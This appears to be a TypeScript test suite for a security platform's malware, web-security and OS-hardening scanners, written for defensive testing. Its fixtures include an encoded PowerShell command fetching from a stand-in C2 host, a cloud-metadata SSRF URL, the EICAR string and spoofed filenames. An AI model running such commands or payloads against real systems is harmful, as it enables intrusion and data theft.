import { describe, expect, it, vi } from "vitest";
import {
  runMalwareFileBufferScan,
  runMalwareHashScan,
} from "@/lib/tools/malware-scan";
import { runOsHardeningAudit } from "@/lib/tools/os-hardening";
import { collectLocalHostOsSnapshot } from "@/lib/tools/os-hardening-local";
import {
  OS_HARDENING_DEMO_PRESETS,
  generateReadOnlyCollectorScript,
} from "@/lib/tools/os-hardening-scripts";
import { runWebSecurityScan } from "@/lib/tools/web-security";
import { ScanJobPayloadSchema } from "@/workers/queues";

describe("Stage 4C Specialized Scanners & OS Hardening", () => {
  it("flags malicious hash via MalwareBazaar + VirusTotal and detects double-extension filenames", async () => {
    const fakeFetch = vi.fn(async (input: string | URL | Request) => {
      const url = String(input);
      if (url.includes("mb-api.abuse.ch")) {
        return new Response(
          JSON.stringify({
            query_status: "ok",
            data: [
              {
                signature: "AgentTesla",
                file_type: "exe",
                tags: ["stealer", "exe"],
                first_seen: "2026-11-01 10:00:00",
              },
            ],
          }),
          { status: 200, headers: { "content-type": "application/json" } },
        );
      }
      if (url.includes("virustotal.com")) {
        return new Response(
          JSON.stringify({
            data: {
              attributes: {
                last_analysis_stats: {
                  malicious: 42,
                  suspicious: 2,
                  undetected: 20,
                  harmless: 0,
                },
                popular_threat_classification: {
                  suggested_threat_label: "trojan.agenttesla/stealer",
                },
              },
            },
          }),
          { status: 200, headers: { "content-type": "application/json" } },
        );
      }
      return new Response("{}", { status: 404 });
    }) as unknown as typeof fetch;

    const report = await runMalwareHashScan(
      {
        sha256: "b".repeat(64),
        fileName: "invoice_tagihan.pdf.exe",
        allowExternalHashLookup: true,
      },
      {
        fetchImpl: fakeFetch,
        abuseChAuthKey: "test-abusech",
        virusTotalApiKey: "test-vt",
      },
    );

    expect(report.verdict).toBe("malicious");
    expect(report.riskScore).toBeGreaterThanOrEqual(92);
    expect(report.malwareBazaar.found).toBe(true);
    expect(report.malwareBazaar.signature).toBe("AgentTesla");
    expect(report.virusTotal.malicious).toBe(42);
    expect(report.staticSignals.length).toBeGreaterThanOrEqual(1);
    expect(report.sourcesUsed).toEqual(
      expect.arrayContaining(["malwarebazaar_abuse_ch", "virustotal_v3"]),
    );
  });

  it("blocks private/metadata SSRF targets and grades public web security headers + TLS", async () => {
    await expect(
      runWebSecurityScan({ targetUrl: "http://169.254.169.254/latest/meta-data" }),
    ).rejects.toThrow(/SSRF Guard/);

    const fakeFetch = vi.fn(async (input: string | URL | Request) => {
      const url = String(input);
      if (url.includes("urlscan.io")) {
        return new Response(JSON.stringify({ total: 2, results: [] }), {
          status: 200,
          headers: { "content-type": "application/json" },
        });
      }
      return new Response("<html>ok</html>", {
        status: 200,
        headers: {
          "strict-transport-security": "max-age=31536000; includeSubDomains",
          "content-security-policy": "default-src 'self'",
          "x-frame-options": "DENY",
          "x-content-type-options": "nosniff",
          "referrer-policy": "strict-origin-when-cross-origin",
          "permissions-policy": "camera=()",
        },
      });
    }) as unknown as typeof fetch;

    const report = await runWebSecurityScan(
      { targetUrl: "https://portal.example.org" },
      {
        fetchImpl: fakeFetch,
        dnsLookupImpl: async () => [{ address: "93.184.216.34" }],
        tlsInspectImpl: async () => ({
          inspected: true,
          protocol: "TLSv1.3",
          subjectCn: "portal.example.org",
          issuer: "Let's Encrypt",
          validTo: new Date(Date.now() + 60 * 86_400_000).toISOString(),
          daysRemaining: 60,
          isExpired: false,
        }),
      },
    );

    expect(report.grade).toBe("A");
    expect(report.securityScore).toBe(100);
    expect(report.tls.protocol).toBe("TLSv1.3");
    expect(report.sourcesUsed).toEqual(
      expect.arrayContaining([
        "http_security_headers",
        "node_tls_certificate_inspector",
        "urlscan_io",
      ]),
    );
  });

  it("audits Linux CIS Benchmark controls and queries OSV.dev CVEs for OS Hardening", async () => {
    const fakeFetch = vi.fn(async () => {
      return new Response(
        JSON.stringify({
          vulns: [
            {
              id: "UBUNTU-CVE-2024-6387",
              summary: "OpenSSH regreSSHion signal handler race condition",
              aliases: ["CVE-2024-6387"],
            },
          ],
        }),
        { status: 200, headers: { "content-type": "application/json" } },
      );
    }) as unknown as typeof fetch;

    const report = await runOsHardeningAudit(
      {
        osFamily: "linux",
        hostname: "srv-takalar-01",
        osVersion: "Ubuntu 22.04 LTS",
        configSnapshot: [
          "PermitRootLogin yes",
          "PasswordAuthentication yes",
          "PermitEmptyPasswords no",
          "MaxAuthTries 6",
          "net.ipv4.ip_forward = 1",
          "net.ipv4.tcp_syncookies = 1",
          "kernel.randomize_va_space = 2",
          "ufw status: inactive",
        ].join("\n"),
        packages: [
          { name: "openssh-server", version: "1:8.9p1-3ubuntu0.1", ecosystem: "Ubuntu" },
        ],
      },
      { fetchImpl: fakeFetch },
    );

    expect(report.riskLevel).toBe("critical");
    expect(report.failedCount).toBeGreaterThanOrEqual(4);
    expect(report.cveFindings).toHaveLength(1);
    expect(report.cveFindings[0]?.aliases).toContain("CVE-2024-6387");
    expect(report.requiresHitlForRemediation).toBe(true);
    expect(report.sourcesUsed).toEqual(
      expect.arrayContaining(["cis_benchmark_linux_rule_engine", "osv_dev_cve_api"]),
    );
  });

  it("validates os_hardening payload in ScanJobPayloadSchema", () => {
    const parsed = ScanJobPayloadSchema.parse({
      module: "os_hardening",
      incidentId: "a1000000-0000-4000-8000-000000000001",
      osFamily: "windows",
      hostname: "dc-instansi-01",
      osVersion: "Windows Server 2022",
      configSnapshot: "SMB1Protocol: False\nUserAuthentication = 1\nMinimumPasswordLength = 14",
      packages: [],
    });

    expect(parsed.module).toBe("os_hardening");
  });

  it("inspects uploaded file buffers for EICAR, extension spoofing (PE disguised as PDF), and benign text", async () => {
    const eicarBuffer = Buffer.from(
      "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",
      "utf8",
    );
    const eicarReport = await runMalwareFileBufferScan({
      buffer: eicarBuffer,
      fileName: "uji-eicar.txt",
      allowExternalHashLookup: false,
    });
    expect(eicarReport.verdict).toBe("malicious");
    expect(eicarReport.binaryInspection?.eicarDetected).toBe(true);
    expect(eicarReport.sha256).toHaveLength(64);

    // Trailing whitespace filename spoofing (PE/MZ disguised as "dokumen-resmi.pdf ")
    const spoofedBuffer = Buffer.concat([
      Buffer.from([0x4d, 0x5a, 0x90, 0x00]),
      Buffer.from("powershell.exe -enc SQBFAFgA https://c2.evil-demo.xyz/drop 203.0.113.77"),
    ]);
    const spoofReport = await runMalwareFileBufferScan({
      buffer: spoofedBuffer,
      fileName: "dokumen-resmi.pdf ",
      allowExternalHashLookup: false,
    });
    expect(spoofReport.verdict).toBe("malicious");
    expect(spoofReport.binaryInspection?.extensionSpoofingDetected).toBe(true);
    expect(spoofReport.binaryInspection?.detectedMagicType).toContain("PE/MZ");
    expect(spoofReport.binaryInspection?.suspiciousPatterns.length).toBeGreaterThan(0);
    expect(spoofReport.binaryInspection?.extractedUrls).toContain(
      "https://c2.evil-demo.xyz/drop",
    );
    expect(spoofReport.binaryInspection?.extractedIps).toContain("203.0.113.77");

    // Offline scan with 0 static signals returns 'unknown' (not false 'benign' without AV lookup)
    const offlineCleanReport = await runMalwareFileBufferScan({
      buffer: Buffer.from("Laporan operasional SOC harian instansi berjalan normal.", "utf8"),
      fileName: "laporan-harian.txt",
      allowExternalHashLookup: false,
    });
    expect(offlineCleanReport.verdict).toBe("unknown");
    expect(offlineCleanReport.binaryInspection?.extensionSpoofingDetected).toBe(false);

    // Unicode RTLO + PDF JavaScript / OpenAction + Office vbaProject.bin detection
    const pdfMacroReport = await runMalwareFileBufferScan({
      buffer: Buffer.from("%PDF-1.7 /OpenAction /JavaScript vbaProject.bin", "utf8"),
      fileName: "tagihan\u202Efdp.exe",
      allowExternalHashLookup: false,
    });
    expect(pdfMacroReport.verdict).toBe("malicious");
    expect(pdfMacroReport.binaryInspection?.rtloSpoofingDetected).toBe(true);
    expect(pdfMacroReport.binaryInspection?.suspiciousPatterns.length).toBeGreaterThanOrEqual(2);

    // Zero-dependency ZIP archive inspector: encrypted bit flag (0x0001) + nested payload.exe
    const entryName = Buffer.from("dokumen/payload.exe", "utf8");
    const zipHeader = Buffer.alloc(30 + entryName.length);
    zipHeader.writeUInt32LE(0x04034b50, 0); // PK\x03\x04
    zipHeader.writeUInt16LE(0x0001, 6); // encrypted flag
    zipHeader.writeUInt16LE(entryName.length, 26);
    entryName.copy(zipHeader, 30);

    const zipReport = await runMalwareFileBufferScan({
      buffer: zipHeader,
      fileName: "lampiran-rahasia.zip",
      allowExternalHashLookup: false,
    });
    expect(zipReport.binaryInspection?.zipArchive?.isZip).toBe(true);
    expect(zipReport.binaryInspection?.zipArchive?.isPasswordProtected).toBe(true);
    expect(zipReport.binaryInspection?.zipArchive?.suspiciousEntries).toContain(
      "dokumen/payload.exe",
    );
    expect(zipReport.riskScore).toBeGreaterThanOrEqual(78);

    // Forensics outputs: entropyProfile, hexPreview, MITRE ATT&CK mapping & YARA rule
    expect(spoofReport.binaryInspection?.entropyProfile?.length).toBeGreaterThanOrEqual(1);
    expect(spoofReport.binaryInspection?.hexPreview).toContain("4D 5A 90 00");
    expect(spoofReport.mitreTechniques?.map((t) => t.techniqueId)).toEqual(
      expect.arrayContaining(["T1036.007", "T1059.001"]),
    );
    expect(spoofReport.yaraRule).toContain('import "hash"');
    expect(spoofReport.yaraRule).toContain(spoofReport.sha256);
  });

  it("audits Windows employee workstation snapshots, generates Executive Brief + PowerShell remediation & read-only collector", async () => {
    const vulnerablePreset = OS_HARDENING_DEMO_PRESETS.find(
      (p) => p.id === "win-workstation-vuln",
    );
    expect(vulnerablePreset).toBeDefined();

    const vulnReport = await runOsHardeningAudit({
      osFamily: "windows",
      assetProfile: "workstation",
      hostname: vulnerablePreset!.hostname,
      osVersion: vulnerablePreset!.osVersion,
      configSnapshot: vulnerablePreset!.configSnapshot,
      packages: [],
    });

    expect(vulnReport.assetProfile).toBe("workstation");
    expect(vulnReport.controls).toHaveLength(12);
    expect(vulnReport.riskLevel).toBe("critical");
    expect(vulnReport.executiveBrief.readinessStatus).toBe("kritis_belum_layak");
    expect(vulnReport.executiveBrief.projectedScoreAfterHardening).toBeGreaterThan(
      vulnReport.complianceScore,
    );
    expect(vulnReport.executiveBrief.standardsCoverage).toHaveLength(3);
    expect(vulnReport.remediationScript.language).toBe("powershell");
    expect(vulnReport.remediationScript.controlCount).toBeGreaterThanOrEqual(10);
    expect(vulnReport.remediationScript.content).toContain("Enable-BitLocker");
    expect(vulnReport.remediationScript.content).toContain("Set-NetFirewallProfile");

    // Verify real `net accounts` output & hardened workstation passes cleanly
    const hardenedReport = await runOsHardeningAudit({
      osFamily: "windows",
      assetProfile: "workstation",
      hostname: "LAPTOP-PIMPINAN-01",
      osVersion: "Windows 11 Enterprise",
      configSnapshot: [
        "SMB1Protocol: False",
        "RealTimeProtectionEnabled: True",
        "FirewallProfiles: All Enabled",
        "BitLockerProtectionStatus: On",
        "fDenyTSConnections = 1",
        "Minimum password length: 14",
        "EnableLUA = 1",
        "GuestAccountEnabled = False",
        "EnableMulticast = 0",
        "EnableScriptBlockLogging = 1",
        "PUAProtection = 1",
        "MemoryIntegrity = 1",
      ].join("\n"),
      packages: [],
    });

    expect(hardenedReport.complianceScore).toBe(100);
    expect(hardenedReport.failedCount).toBe(0);
    expect(hardenedReport.executiveBrief.readinessStatus).toBe("siap_operasi");

    // Verify read-only collector generator for employee laptops & Linux servers
    const winCollector = generateReadOnlyCollectorScript("windows", "workstation");
    expect(winCollector.fileName).toBe("guardians-selfcheck-windows.ps1");
    expect(winCollector.fullScript).toContain("Get-MpComputerStatus");
    expect(winCollector.fullScript).toContain("Get-BitLockerVolume");

    const linuxCollector = generateReadOnlyCollectorScript("linux", "server");
    expect(linuxCollector.fileName).toBe("guardians-servercheck-linux.sh");
    expect(linuxCollector.fullScript).toContain("/etc/ssh/sshd_config");
  });

  it("collects authentic read-only telemetry via native Guardians-OS-Scanner.exe and detects real Windows Security status", async () => {
    const telemetry = await collectLocalHostOsSnapshot();
    expect(telemetry.hostname.length).toBeGreaterThan(0);
    expect(telemetry.cpuCount).toBeGreaterThan(0);
    expect(telemetry.totalMemoryGb).toBeGreaterThan(0);
    expect(telemetry.configSnapshot).toContain("Hostname:");
    if (process.platform === "win32") {
      expect(telemetry.collectorEngine).toContain("Guardians-OS-Scanner.exe");
    }

    const liveAudit = await runOsHardeningAudit({
      osFamily: telemetry.osFamily,
      assetProfile: telemetry.assetProfile,
      hostname: telemetry.hostname,
      osVersion: telemetry.osVersion,
      configSnapshot: telemetry.configSnapshot,
      packages: [],
    });

    expect(liveAudit.hostname).toBe(telemetry.hostname);
    expect(liveAudit.controls.length).toBeGreaterThanOrEqual(12);
    // Proves real host controls were parsed (not stuck at all-warn fallback!)
    expect(liveAudit.passedCount).toBeGreaterThan(0);

    // Registry-based Windows checks work without WMI/Admin
    const regReport = await runOsHardeningAudit({
      osFamily: "windows",
      assetProfile: "workstation",
      hostname: "REG-HOST",
      osVersion: "Windows 11 Home 25H2 (Build 26200)",
      configSnapshot: [
        "SMB1Protocol: False",
        "WinDefendStart = 2",
        "DisableRealtimeMonitoring = 0",
        "FirewallDomain = 1",
        "FirewallPrivate = 1",
        "FirewallPublic = 1",
        "BitLockerProtectionStatus: On",
        "fDenyTSConnections = 1",
        "Minimum password length: 12",
        "EnableLUA = 1",
        "Account active No",
        "EnableMulticast = 0",
        "EnableScriptBlockLogging = 1",
        "PUAProtection = 1",
        "MemoryIntegrity = 1",
        "ExposedTcpPorts = 23,445,3389",
      ].join("\n"),
      packages: [],
    });

    expect(regReport.complianceScore).toBe(100);
    expect(regReport.failedCount).toBe(0);
    expect(regReport.exposedPorts).toHaveLength(3);
    expect(regReport.exposedPorts[0]).toMatchObject({
      port: 23,
      risk: "critical",
    });
  });
});
